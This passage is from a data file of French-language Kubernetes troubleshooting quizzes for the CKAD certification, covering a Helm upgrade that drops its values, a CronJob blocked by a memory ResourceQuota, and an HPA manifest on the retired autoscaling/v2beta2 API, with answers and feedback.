        { t: "Le chart 1.5.0 est cassé.", m: 6, fb: "Le message vient d'un `required` volontaire dans le chart : il protège justement contre une valeur manquante." },
        { t: "La release a été supprimée.", m: 6, fb: "Elle existe toujours : l'upgrade a échoué avant d'appliquer quoi que ce soit." },
        { t: "Il faut d'abord faire `helm repo update`.", m: 6, fb: "Le chart 1.5.0 a été trouvé (l'erreur vient de son template)." }
      ] },
    { q: "Comment retrouver les valeurs utilisées par l'installation actuelle ?",
      ch: [
        { t: "`helm get values fidelite-lyon -n lyon`", ok: true, m: 2,
          ev: [{ c: `$ helm get values fidelite-lyon -n lyon
USER-SUPPLIED VALUES:
franchise: lyon
replicaCount: 2` }],
          fb: "Ce sont les valeurs fournies par l'utilisateur, stockées avec la révision de la release." },
        { t: "`helm show values cloudpizza/fidelite`", m: 6, fb: "Ce sont les valeurs par défaut du chart, pas celles de la release." },
        { t: "`kubectl get configmap -n lyon`", m: 6, fb: "Helm 3 stocke les releases dans des Secrets, encodés ; `helm get values` les lit pour toi." },
        { t: "Les demander à la franchise de Lyon.", m: 8, fb: "Helm les a gardées : inutile de dépendre de la mémoire de quelqu'un." }
      ] },
    { q: "Comment faire l'upgrade correctement ?",
      ch: [
        { t: "`helm upgrade fidelite-lyon cloudpizza/fidelite --version 1.5.0 -n lyon --reuse-values` (ou mieux, `-f lyon.yaml` versionné dans Git).", ok: true, m: 4,
          fb: "Les valeurs de Lyon sont conservées ; un fichier de valeurs versionné rend l'opération reproductible." },
        { t: "Désinstaller puis réinstaller la release en 1.5.0.", m: 15, fb: "Coupure pour la franchise, et perte de l'historique de la release." },
        { t: "Modifier le Deployment à la main avec `kubectl edit`.", m: 10, fb: "La release Helm et le cluster divergent ; le prochain upgrade écrasera la modification." },
        { t: "`helm rollback fidelite-lyon`.", m: 6, fb: "Rien à annuler : l'upgrade a échoué avant d'appliquer quoi que ce soit, et on n'aurait toujours pas la 1.5.0." }
      ] }
  ],
  fin: { txt: "L'upgrade passe à 9 h 15. Jade crée `franchises/lyon.yaml` dans le dépôt : la prochaine mise à jour se fera avec `-f`, sans rien deviner.",
    lecons: ["`helm upgrade` ne reprend pas les valeurs précédentes : `--reuse-values` ou `-f`.", "`helm get values` (release) ≠ `helm show values` (chart).", "Un `required` dans un chart échoue tôt, avant d'appliquer quoi que ce soit.", "Versionner les fichiers de valeurs de chaque installation."] }
},

{ id: "quota-cronjob", cert: "ckad",
  titre: "Le CronJob qui ne crée aucun Pod",
  accroche: "Le CronJob d'expiration crée bien ses Jobs chaque nuit. Mais aucun Job n'a jamais lancé de Pod.",
  decor: "Vendredi. Les points de plus d'un an auraient dû expirer depuis trois nuits. Malik regarde : trois Jobs `expiration-points-…` existent, tous avec `0/1` complétion et aucun Pod. La veille du premier échec, Jade avait posé un quota sur le namespace `fidelite`.",
  refs: ["ckad/04-application-environment-configuration-and-security/03-requests-limits-quotas/02-quotas-et-limitrange", "ckad/01-application-design-and-build/02-workload-resources/04-job-et-cronjob", "ckad/03-application-observability-and-maintenance/05-debugging/01-la-methode"],
  etapes: [
    { ev: [{ c: `$ kubectl get jobs -n fidelite
NAME                         STATUS    COMPLETIONS   DURATION   AGE
expiration-points-29011260   Running   0/1           3d         3d
expiration-points-29012700   Running   0/1           2d         2d
$ kubectl get pods -n fidelite -l job-name=expiration-points-29012700
No resources found in fidelite namespace.` }],
      q: "Où chercher pourquoi le Job n'a aucun Pod ?",
      ch: [
        { t: "Dans les événements du Job : `kubectl describe job expiration-points-29012700 -n fidelite`.", ok: true, m: 2,
          ev: [{ c: `Events:
  Warning  FailedCreate  job-controller  Error creating: pods "expiration-points-29012700-" is forbidden:
  failed quota: fidelite-quota: must specify limits.memory for: expirer; requests.memory for: expirer` }],
          fb: "C'est le contrôleur de Jobs qui crée les Pods : c'est lui qui reçoit le refus." },
        { t: "`kubectl logs job/expiration-points-29012700`", m: 6, fb: "Aucun Pod, donc aucun log." },
        { t: "Dans les événements du CronJob.", m: 4, fb: "Le CronJob a bien créé les Jobs ; le blocage est un niveau plus bas, à la création des Pods." },
        { t: "`kubectl get nodes`", m: 6, fb: "Les Pods n'ont même pas été créés : ce n'est pas un problème de placement." }
      ] },
    { q: "Quelle est la cause ?",
      ch: [
        { t: "Le quota porte sur la mémoire : chaque Pod doit déclarer requests et limits mémoire, et le conteneur `expirer` n'en déclare pas (aucun LimitRange ne les fournit).", ok: true, m: 2,
          fb: "Le Deployment `fidelite` avait ses ressources ; le CronJob, écrit plus tôt, n'en avait pas." },
        { t: "Le quota de Pods est atteint.", m: 6, fb: "Le message serait « exceeded quota … pods ». Ici, il manque des valeurs." },
        { t: "Le CronJob est suspendu.", m: 6, fb: "Il crée bien des Jobs chaque nuit." },
        { t: "Le ServiceAccount n'a pas le droit de créer des Pods.", m: 6, fb: "Ce n'est pas le ServiceAccount du Pod qui crée le Pod, c'est le contrôleur de Jobs. Et le refus vient du quota." }
      ] },
    { q: "Comment corriger durablement ?",
      ch: [
        { t: "Ajouter `resources` (requests et limits mémoire et CPU) au conteneur du `jobTemplate` dans le dépôt ; et proposer à Jade un LimitRange pour les oublis futurs.", ok: true, m: 5,
          fb: "Puis `kubectl create job rattrapage --from=cronjob/expiration-points` pour rattraper les nuits manquées, et supprimer les Jobs bloqués." },
        { t: "Supprimer le quota du namespace.", m: 12, fb: "On retire une protection utile pour l'oubli d'un seul manifeste." },
        { t: "Relancer les Jobs bloqués.", m: 8, fb: "Ils échoueront de la même façon tant que le template n'a pas de ressources." },
        { t: "Transformer le CronJob en Deployment.", m: 12, fb: "Un travail qui se termine n'a rien à faire dans un Deployment ; et le quota s'appliquerait aussi." }
      ] }
  ],
  fin: { txt: "La correction est fusionnée à 11 h ; le Job de rattrapage expire 18 400 soldes en 4 minutes. Jade ajoute le LimitRange `defauts` au namespace.",
    lecons: ["Un Job sans Pod : lire les événements du Job (FailedCreate).", "Un quota sur la mémoire ou le CPU oblige chaque Pod à déclarer ses valeurs.", "Le LimitRange fournit des valeurs par défaut et évite ces refus.", "Après une panne de CronJob : `create job --from=cronjob/…` pour rattraper."] }
},

{ id: "api-retiree", cert: "ckad",
  titre: "La synchronisation qui casse après la mise à jour",
  accroche: "Le cluster vient de passer en 1.37. L'Application Argo CD de la franchise de Nice refuse de se synchroniser.",
  decor: "Lundi, 8 h. Jade a mis à jour le cluster pendant le week-end. Tout est vert… sauf `fidelite-nice`, qui affiche « Sync failed ». Ses manifestes ont été écrits en 2022 par un prestataire.",
  refs: ["ckad/03-application-observability-and-maintenance/01-api-deprecations/01-versions-d-api", "ckad/03-application-observability-and-maintenance/01-api-deprecations/02-migrer-un-manifeste"],
  etapes: [
    { ev: [{ c: `$ argocd app get fidelite-nice | grep -A2 "SyncError"
SyncError  one or more objects failed to apply, reason: resource mapping not found for name:
"fidelite" namespace: "nice" from "hpa.yaml": no matches for kind "HorizontalPodAutoscaler" in version "autoscaling/v2beta2"` }],
      q: "Que signifie cette erreur ?",
      ch: [
        { t: "La version d'API `autoscaling/v2beta2` n'est plus servie par le cluster : le manifeste doit être migré.", ok: true, m: 2,
          fb: "Elle a été retirée en Kubernetes 1.26. Le cluster de Nice n'avait pas été mis à jour depuis longtemps, et le manifeste non plus." },
        { t: "Le HPA a été supprimé pendant la mise à jour.", m: 6, fb: "Le message parle du kind et de la version d'API, pas d'un objet supprimé." },
        { t: "metrics-server n'est pas installé.", m: 6, fb: "Le HPA ne serait pas créé du tout : l'API refuse le type avant même de regarder les métriques." },
        { t: "Il manque une CRD pour les HPA.", m: 6, fb: "Le HPA est une ressource native. Le message suggère une CRD car c'est la cause la plus fréquente d'un kind inconnu." }
      ] },
    { q: "Quelle version utiliser, et que faut-il changer ?",
      ch: [
        { t: "`autoscaling/v2` : la structure (`metrics`, `target`) est la même qu'en v2beta2, seule la ligne `apiVersion` change ; on valide avec `--dry-run=server`.", ok: true, m: 3,
          ev: [{ c: `$ sed -i 's#autoscaling/v2beta2#autoscaling/v2#' hpa.yaml
$ kubectl apply --dry-run=server -f hpa.yaml -n nice
horizontalpodautoscaler.autoscaling/fidelite created (server dry run)` }],
          fb: "Ici le changement est simple. Ce n'est pas toujours le cas (Ingress v1beta1 → v1 change la forme du backend)." },
        { t: "`autoscaling/v1` : la plus stable.", m: 8, fb: "La v1 n'a pas de champ `metrics` (seulement `targetCPUUtilizationPercentage`) : le manifeste serait refusé." },
        { t: "Revenir à la version précédente du cluster.", m: 20, fb: "On ne revient pas en arrière sur une mise à jour de cluster pour un manifeste en retard." },
        { t: "Supprimer le HPA de l'application.", m: 10, fb: "Nice perdrait l'autoscaling pour éviter une modification d'une ligne." }
      ] },
    { q: "Comment éviter que ça se reproduise ?",
      ch: [
        { t: "Valider tous les manifestes en CI contre la version cible du cluster (`--dry-run=server`, ou un outil de détection des API dépréciées) avant chaque mise à jour, et lire les avertissements « deprecated ».", ok: true, m: 3,
          fb: "Les avertissements étaient affichés depuis des mois : personne ne les lisait." },
        { t: "Ne plus jamais mettre à jour le cluster.", m: 15, fb: "Plus de correctifs de sécurité, et une marche encore plus haute le jour où il le faudra." },
        { t: "N'utiliser que des versions alpha.", m: 15, fb: "C'est le contraire : les versions alpha peuvent disparaître à tout moment." },
        { t: "Copier les manifestes de prod dans chaque franchise.", m: 8, fb: "On multiplie les copies à maintenir, sans résoudre la vérification." }
      ] }
  ],
  fin: { txt: "La merge request est fusionnée à 8 h 40 ; Argo CD resynchronise Nice. Jade ajoute à la CI une étape qui valide chaque dossier contre la prochaine version de Kubernetes.",
    lecons: ["« no matches for kind … in version … » = version d'API non servie (souvent retirée).", "`kubectl api-resources` donne la bonne version ; `--dry-run=server` valide.", "Une version beta dépréciée a un compte à rebours : migrer dès le premier avertissement.", "Changer l'apiVersion ne suffit pas toujours : vérifier la structure avec `kubectl explain`."] }
}

];
